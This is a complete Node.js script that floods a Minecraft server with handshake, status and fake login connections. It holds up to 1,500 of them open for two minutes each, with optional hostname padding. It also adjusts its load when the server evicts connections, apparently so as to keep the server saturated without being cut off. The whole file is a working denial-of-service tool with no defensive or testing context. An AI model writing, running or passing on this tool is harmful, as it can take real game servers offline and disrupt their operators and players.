#!/usr/bin/env node
// mcf.js <host> <port> [maxInflight]
// Targets a held-connection count instead of a rate. Self-tunes with hysteresis.
// env: MODE=status|login|mix   PAD=1   PROTO=<n>
const net = require('net');
const crypto = require('crypto');

const HOST = process.argv[2];
const PORT = parseInt(process.argv[3], 10);
const MAX_TARGET = parseInt(process.argv[4] || '1500', 10);
const MODE = process.env.MODE || 'mix';
const PAD = process.env.PAD === '1';
const HOLD_MS = 120000;

if (!HOST || !PORT) { console.error('usage: node mcf.js <host> <port> [maxInflight]'); process.exit(1); }

const vi = n => { const o = []; n >>>= 0; do { let b = n & 0x7f; n >>>= 7; if (n) b |= 0x80; o.push(b); } while (n); return Buffer.from(o); };
const fr = p => Buffer.concat([vi(p.length), p]);
const addrBuf = Buffer.from(PAD ? HOST + '.' + 'x'.repeat(180) : HOST);
const portBuf = Buffer.alloc(2); portBuf.writeUInt16BE(PORT);
const hs = (p, s) => fr(Buffer.concat([vi(0), vi(p), vi(addrBuf.length), addrBuf, portBuf, vi(s)]));
const statusReq = fr(Buffer.from([0]));

function loginStart(p) {
  const n = Buffer.from('b' + crypto.randomBytes(8).toString('hex').slice(0, 15));
  const a = [vi(0), vi(n.length), n];
  if (p >= 764) a.push(crypto.randomBytes(16));
  return fr(Buffer.concat(a));
}

function detect() {
  return new Promise(r => {
    const s = net.connect(PORT, HOST, () => s.write(Buffer.concat([hs(774, 1), statusReq])));
    const c = []; let d = false;
    const fin = v => { if (d) return; d = true; s.destroy(); r(v); };
    s.on('data', b => {
      c.push(b); const x = Buffer.concat(c);
      const i = x.indexOf(0x7b); if (i < 0) return;
      const j = x.lastIndexOf(0x7d); if (j <= i) return;
      try { const o = JSON.parse(x.slice(i, j + 1).toString()); if (o?.version?.protocol) fin(o.version.protocol); } catch (e) {}
    });
    s.on('error', () => fin(null));
    s.setTimeout(5000, () => fin(null));
  });
}

let proto = parseInt(process.env.PROTO || '0', 10) || 774;
let target = 100, peak = 0, held = 0, inflight = 0, bad = 0, cooldown = 0;
let okWin = 0, errWin = 0;

function open() {
  if (inflight >= target) return;
  inflight++;
  const login = MODE === 'login' || (MODE === 'mix' && Math.random() < 0.25);
  const payload = login
    ? Buffer.concat([hs(proto, 2), loginStart(proto)])
    : Buffer.concat([hs(proto, 1), statusReq]);

  const s = net.connect(PORT, HOST);
  let done = false, counted = false;
  const fin = () => { if (done) return; done = true; if (counted) held--; inflight--; s.destroy(); };
  s.setNoDelay(true);
  s.on('connect', () => { counted = true; held++; okWin++; if (held > peak) peak = held; s.write(payload); });
  s.on('data', () => {});
  s.on('end', fin);
  s.on('error', () => { errWin++; fin(); });
  s.setTimeout(HOLD_MS, fin);
}

(async () => {
  if (!process.env.PROTO) { const d = await detect(); if (d) proto = d; }
  console.log(`target ${HOST}:${PORT} proto=${proto} mode=${MODE} maxTarget=${MAX_TARGET}`);

  setInterval(() => {
    const want = Math.min(Math.max(2, Math.ceil(target / 60)), target - inflight);
    for (let i = 0; i < want; i++) open();
  }, 50);

  setInterval(() => {
    const tot = okWin + errWin;
    const errPct = tot ? errWin / tot : 0;
    const now = Date.now();

    if (peak > 400 && held < peak * 0.6) {
      // server evicted everything — back off hard, then hold
      target = Math.max(80, Math.floor(peak * 0.45));
      bad = 0; cooldown = now + 12000;
      console.log(`>> EVICTION, target -> ${target}`);
    } else if (now > cooldown) {
      if (errPct > 0.30) {
        if (++bad >= 2) { target = Math.max(80, Math.floor(target * 0.75)); bad = 0; cooldown = now + 6000; }
      } else if (errPct < 0.05 && held > target * 0.90) {
        target = Math.min(MAX_TARGET, Math.floor(target * 1.15)); bad = 0;
      }
    }

    console.log(`held=${held} target=${target} peak=${peak} inflight=${inflight} ok/s=${Math.round(okWin / 3)} err/s=${Math.round(errWin / 3)} err%=${(errPct * 100).toFixed(0)}`);
    okWin = 0; errWin = 0;
  }, 3000);

  process.on('SIGINT', () => { console.log(`\npeak ${peak}`); process.exit(0); });
})();